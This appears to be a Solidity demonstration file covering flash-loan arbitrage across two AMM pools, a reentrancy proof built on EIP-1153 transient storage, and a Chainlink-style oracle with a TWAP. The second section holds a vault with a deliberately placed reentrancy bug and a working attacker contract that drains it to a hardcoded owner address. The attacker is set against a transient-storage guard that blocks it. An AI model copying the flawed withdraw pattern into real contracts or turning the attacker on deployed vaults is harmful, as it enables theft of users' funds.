// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IUniswapV2PairLike {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IERC3156FlashBorrower {
    function onFlashLoan(
        address initiator,
        address token,
        uint256 amount,
        uint256 fee,
        bytes calldata data
    ) external returns (bytes32);
}

interface IERC3156FlashLender {
    function flashFee(address token, uint256 amount) external view returns (uint256);
    function flashLoan(
        IERC3156FlashBorrower receiver,
        address token,
        uint256 amount,
        bytes calldata data
    ) external returns (bool);
}

// ============================================================================
// 1. Cross-Contract Flash-Loan Arbitrage Composability
// ============================================================================

contract ArbPool {
    IERC20 public immutable tokenA;
    IERC20 public immutable tokenB;
    uint256 public reserveA;
    uint256 public reserveB;

    event LiquidityAdded(address indexed provider, uint256 amountA, uint256 amountB);
    event Swap(address indexed sender, address indexed tokenIn, uint256 amountIn, uint256 amountOut);

    constructor(address _tokenA, address _tokenB) {
        require(_tokenA != _tokenB && _tokenA != address(0) && _tokenB != address(0), "INVALID_TOKENS");
        tokenA = IERC20(_tokenA);
        tokenB = IERC20(_tokenB);
    }

    function addLiquidity(uint256 amountA, uint256 amountB) external {
        require(amountA > 0 && amountB > 0, "ZERO_LIQ");
        require(tokenA.transferFrom(msg.sender, address(this), amountA), "TFA_FAIL");
        require(tokenB.transferFrom(msg.sender, address(this), amountB), "TFB_FAIL");
        reserveA += amountA;
        reserveB += amountB;
        emit LiquidityAdded(msg.sender, amountA, amountB);
    }

    function getAmountOut(address tokenIn, uint256 amountIn) public view returns (uint256 amountOut) {
        require(amountIn > 0, "ZERO_IN");
        bool isA = tokenIn == address(tokenA);
        require(isA || tokenIn == address(tokenB), "BAD_TOKEN");
        (uint256 rIn, uint256 rOut) = isA ? (reserveA, reserveB) : (reserveB, reserveA);
        uint256 amountInWithFee = amountIn * 997;
        amountOut = (amountInWithFee * rOut) / (rIn * 1000 + amountInWithFee);
    }

    function swapExactIn(address tokenIn, uint256 amountIn, uint256 minOut, address to) external returns (uint256 amountOut) {
        require(amountIn > 0 && to != address(0), "BAD_SWAP");
        bool isA = tokenIn == address(tokenA);
        require(isA || tokenIn == address(tokenB), "BAD_TOKEN");
        amountOut = getAmountOut(tokenIn, amountIn);
        require(amountOut >= minOut && amountOut > 0, "SLIPPAGE");

        if (isA) {
            require(tokenA.transferFrom(msg.sender, address(this), amountIn), "IN_A_FAIL");
            reserveA += amountIn;
            reserveB -= amountOut;
            require(tokenB.transfer(to, amountOut), "OUT_B_FAIL");
        } else {
            require(tokenB.transferFrom(msg.sender, address(this), amountIn), "IN_B_FAIL");
            reserveB += amountIn;
            reserveA -= amountOut;
            require(tokenA.transfer(to, amountOut), "OUT_A_FAIL");
        }
        emit Swap(msg.sender, tokenIn, amountIn, amountOut);
    }
}

contract FlashArbExecutor is IERC3156FlashBorrower {
    bytes32 public constant CALLBACK_SUCCESS = keccak256("ERC3156FlashBorrower.onFlashLoan");

    address public immutable owner;
    IERC3156FlashLender public immutable lender;
    IUniswapV2PairLike public immutable pairV2;
    ArbPool public immutable arbPool;
    IERC20 public immutable tokenXFA;
    IERC20 public immutable tokenXFB;

    uint256 public totalProfit;
    uint256 public arbCount;

    event ArbitrageExecuted(
        uint256 borrowedXFA,
        uint256 swappedXFB,
        uint256 returnedXFA,
        uint256 lenderFee,
        uint256 netProfit
    );

    constructor(
        address _lender,
        address _pairV2,
        address _arbPool,
        address _tokenXFA,
        address _tokenXFB
    ) {
        owner = address(0x3534a04b204D8f5C1879150D4503E49c5dCf0b90);
        lender = IERC3156FlashLender(_lender);
        pairV2 = IUniswapV2PairLike(_pairV2);
        arbPool = ArbPool(_arbPool);
        tokenXFA = IERC20(_tokenXFA);
        tokenXFB = IERC20(_tokenXFB);
    }

    function executeArbitrage(uint256 borrowAmount, uint256 minProfit) external {
        require(msg.sender == owner, "ONLY_OWNER");
        bytes memory data = abi.encode(minProfit);
        bool ok = lender.flashLoan(this, address(tokenXFA), borrowAmount, data);
        require(ok, "FLASH_LOAN_FAILED");
    }

    function onFlashLoan(
        address initiator,
        address token,
        uint256 amount,
        uint256 fee,
        bytes calldata data
    ) external override returns (bytes32) {
        require(msg.sender == address(lender), "UNTRUSTED_LENDER");
        require(initiator == address(this), "UNTRUSTED_INITIATOR");
        require(token == address(tokenXFA), "UNEXPECTED_TOKEN");

        uint256 minProfit = abi.decode(data, (uint256));

        // Leg 1: Swap XFA -> XFB on live Wave 2 FullAMMPair
        (uint112 r0, uint112 r1, ) = pairV2.getReserves();
        bool xfaIsToken0 = pairV2.token0() == address(tokenXFA);
        (uint256 rIn, uint256 rOut) = xfaIsToken0 ? (uint256(r0), uint256(r1)) : (uint256(r1), uint256(r0));
        uint256 amountInWithFee = amount * 997;
        uint256 xfbOut = (amountInWithFee * rOut) / (rIn * 1000 + amountInWithFee);

        require(tokenXFA.transfer(address(pairV2), amount), "PAIR_TRANSFER_FAIL");
        if (xfaIsToken0) {
            pairV2.swap(0, xfbOut, address(this), "");
        } else {
            pairV2.swap(xfbOut, 0, address(this), "");
        }

        // Leg 2: Swap XFB -> XFA on Wave 6 ArbPool
        require(tokenXFB.approve(address(arbPool), xfbOut), "APPROVE_ARB_FAIL");
        uint256 xfaBack = arbPool.swapExactIn(address(tokenXFB), xfbOut, amount + fee + minProfit, address(this));

        uint256 repayment = amount + fee;
        require(xfaBack >= repayment + minProfit, "UNPROFITABLE");
        uint256 profit = xfaBack - repayment;

        // Approve lender to pull principal + fee
        require(tokenXFA.approve(address(lender), repayment), "APPROVE_LENDER_FAIL");

        totalProfit += profit;
        arbCount += 1;
        emit ArbitrageExecuted(amount, xfbOut, xfaBack, fee, profit);

        return CALLBACK_SUCCESS;
    }
}

// ============================================================================
// 2. EIP-1153 Transient Storage (TSTORE/TLOAD) & EIP-5656 MCOPY Security Proof
// ============================================================================

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract VulnerableVault is IVault {
    mapping(address => uint256) public balances;

    event Deposited(address indexed user, uint256 amount);
    event Withdrawn(address indexed user, uint256 amount);

    function deposit() external payable override {
        require(msg.value > 0, "ZERO_DEPOSIT");
        balances[msg.sender] += msg.value;
        emit Deposited(msg.sender, msg.value);
    }

    // Deliberate checks-effects-interactions bug for live reentrancy demonstration
    function withdraw() external override {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "NO_BALANCE");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "TRANSFER_FAILED");
        unchecked {
            balances[msg.sender] = 0;
        }
        emit Withdrawn(msg.sender, bal);
    }
}

contract TransientGuardedVault is IVault {
    // EIP-1153 transient storage slot
    uint256 private constant REENTRANCY_SLOT = 0x50511153;

    mapping(address => uint256) public balances;
    bytes public lastMcopyResult;

    event Deposited(address indexed user, uint256 amount);
    event Withdrawn(address indexed user, uint256 amount);
    event McopyVerified(bytes32 indexed hash, uint256 length);

    modifier nonReentrantTransient() {
        assembly {
            if tload(REENTRANCY_SLOT) {
                // revert ReentrancyBlocked()
                mstore(0x00, 0xab143c0600000000000000000000000000000000000000000000000000000000)
                revert(0x00, 0x04)
            }
            tstore(REENTRANCY_SLOT, 1)
        }
        _;
        assembly {
            tstore(REENTRANCY_SLOT, 0)
        }
    }

    function deposit() external payable override {
        require(msg.value > 0, "ZERO_DEPOSIT");
        balances[msg.sender] += msg.value;
        emit Deposited(msg.sender, msg.value);
    }

    // Identical interaction-before-effect order, protected purely by EIP-1153 TSTORE/TLOAD
    function withdraw() external override nonReentrantTransient {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "NO_BALANCE");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "TRANSFER_FAILED");
        balances[msg.sender] = 0;
        emit Withdrawn(msg.sender, bal);
    }

    // Live EIP-5656 MCOPY opcode verification
    function mcopyProbe(bytes memory src) public pure returns (bytes memory dst) {
        uint256 len = src.length;
        dst = new bytes(len);
        assembly {
            mcopy(add(dst, 0x20), add(src, 0x20), len)
        }
    }

    function recordMcopy(bytes memory src) external returns (bytes memory dst) {
        dst = mcopyProbe(src);
        lastMcopyResult = dst;
        emit McopyVerified(keccak256(dst), dst.length);
    }

    function readTransientSlot() external view returns (uint256 val) {
        assembly {
            val := tload(REENTRANCY_SLOT)
        }
    }
}

contract ReentrancyAttacker {
    address public immutable owner;
    IVault public target;
    uint256 public attackUnit;
    uint256 public reentryCount;

    event AttackExecuted(address indexed target, uint256 reentryCount, uint256 drainedBalance);

    constructor() {
        owner = address(0x3534a04b204D8f5C1879150D4503E49c5dCf0b90);
    }

    function attack(address _target) external payable {
        require(msg.sender == owner, "ONLY_OWNER");
        require(msg.value > 0, "NEED_SEED");
        target = IVault(_target);
        attackUnit = msg.value;
        reentryCount = 0;

        target.deposit{value: msg.value}();
        target.withdraw();

        emit AttackExecuted(_target, reentryCount, address(this).balance);
    }

    receive() external payable {
        if (address(target).balance >= attackUnit && reentryCount < 10) {
            reentryCount += 1;
            target.withdraw();
        }
    }

    function sweep() external {
        require(msg.sender == owner, "ONLY_OWNER");
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "SWEEP_FAIL");
    }
}

// ============================================================================
// 3. Chainlink AggregatorV3Interface Price Feed + On-Chain TWAP Oracle
// ============================================================================

interface AggregatorV3Interface {
    function decimals() external view returns (uint8);
    function description() external view returns (string memory);
    function version() external view returns (uint256);
    function getRoundData(uint80 _roundId)
        external
        view
        returns (
            uint80 roundId,
            int256 answer,
            uint256 startedAt,
            uint256 updatedAt,
            uint80 answeredInRound
        );
    function latestRoundData()
        external
        view
        returns (
            uint80 roundId,
            int256 answer,
            uint256 startedAt,
            uint256 updatedAt,
            uint80 answeredInRound
        );
}

contract AggregatorV3Oracle is AggregatorV3Interface {
    struct Round {
        int256 answer;
        uint256 startedAt;
        uint256 updatedAt;
        uint80 answeredInRound;
    }

    address public immutable owner;
    uint8 private immutable _decimals;
    string private _description;
    uint80 public latestRound;
    mapping(uint80 => Round) private _rounds;

    event AnswerUpdated(int256 indexed current, uint256 indexed roundId, uint256 updatedAt);

    constructor(uint8 decimals_, string memory description_, int256 initialAnswer) {
        owner = address(0x3534a04b204D8f5C1879150D4503E49c5dCf0b90);
        _decimals = decimals_;
        _description = description_;
        _push(initialAnswer);
    }

    function decimals() external view override returns (uint8) {
        return _decimals;
    }

    function description() external view override returns (string memory) {
        return _description;
    }

    function version() external pure override returns (uint256) {
        return 1;
    }

    function updateAnswer(int256 newAnswer) external {
        require(msg.sender == owner, "ONLY_OWNER");
        require(newAnswer > 0, "NON_POSITIVE");
        _push(newAnswer);
    }

    function _push(int256 answer) internal {
        latestRound += 1;
        uint256 ts = block.timestamp;
        _rounds[latestRound] = Round({
            answer: answer,
            startedAt: ts,
            updatedAt: ts,
            answeredInRound: latestRound
        });
        emit AnswerUpdated(answer, latestRound, ts);
    }

    function getRoundData(uint80 _roundId)
        external
        view
        override
        returns (uint80 roundId, int256 answer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound)
    {
        Round memory r = _rounds[_roundId];
        require(r.updatedAt != 0, "NO_DATA_PRESENT");
        return (_roundId, r.answer, r.startedAt, r.updatedAt, r.answeredInRound);
    }

    function latestRoundData()
        external
        view
        override
        returns (uint80 roundId, int256 answer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound)
    {
        Round memory r = _rounds[latestRound];
        return (latestRound, r.answer, r.startedAt, r.updatedAt, r.answeredInRound);
    }
}

contract SimpleTWAPOracle {
    struct Observation {
        uint256 timestamp;
        uint256 price;
        uint256 priceCumulative;
    }

    AggregatorV3Interface public immutable feed;
    Observation[] public observations;

    event ObservationRecorded(uint256 indexed index, uint256 timestamp, uint256 price, uint256 priceCumulative);

    constructor(address _feed) {
        feed = AggregatorV3Interface(_feed);
        (, int256 ans, , , ) = feed.latestRoundData();
        require(ans > 0, "BAD_FEED");
        observations.push(Observation({
            timestamp: block.timestamp,
            price: uint256(ans),
            priceCumulative: 0
        }));
        emit ObservationRecorded(0, block.timestamp, uint256(ans), 0);
    }

    function observationCount() external view returns (uint256) {
        return observations.length;
    }

    function update() external returns (uint256 idx) {
        (, int256 ans, , , ) = feed.latestRoundData();
        require(ans > 0, "BAD_FEED");
        Observation memory last = observations[observations.length - 1];
        require(block.timestamp > last.timestamp, "SAME_TIMESTAMP");
        uint256 dt = block.timestamp - last.timestamp;
        uint256 nextCum = last.priceCumulative + (last.price * dt);
        idx = observations.length;
        observations.push(Observation({
            timestamp: block.timestamp,
            price: uint256(ans),
            priceCumulative: nextCum
        }));
        emit ObservationRecorded(idx, block.timestamp, uint256(ans), nextCum);
    }

    function consult(uint256 startIdx, uint256 endIdx) external view returns (uint256 twapPrice, uint256 elapsed) {
        require(endIdx > startIdx && endIdx < observations.length, "BAD_RANGE");
        Observation memory oStart = observations[startIdx];
        Observation memory oEnd = observations[endIdx];
        elapsed = oEnd.timestamp - oStart.timestamp;
        require(elapsed > 0, "ZERO_ELAPSED");
        twapPrice = (oEnd.priceCumulative - oStart.priceCumulative) / elapsed;
    }
}
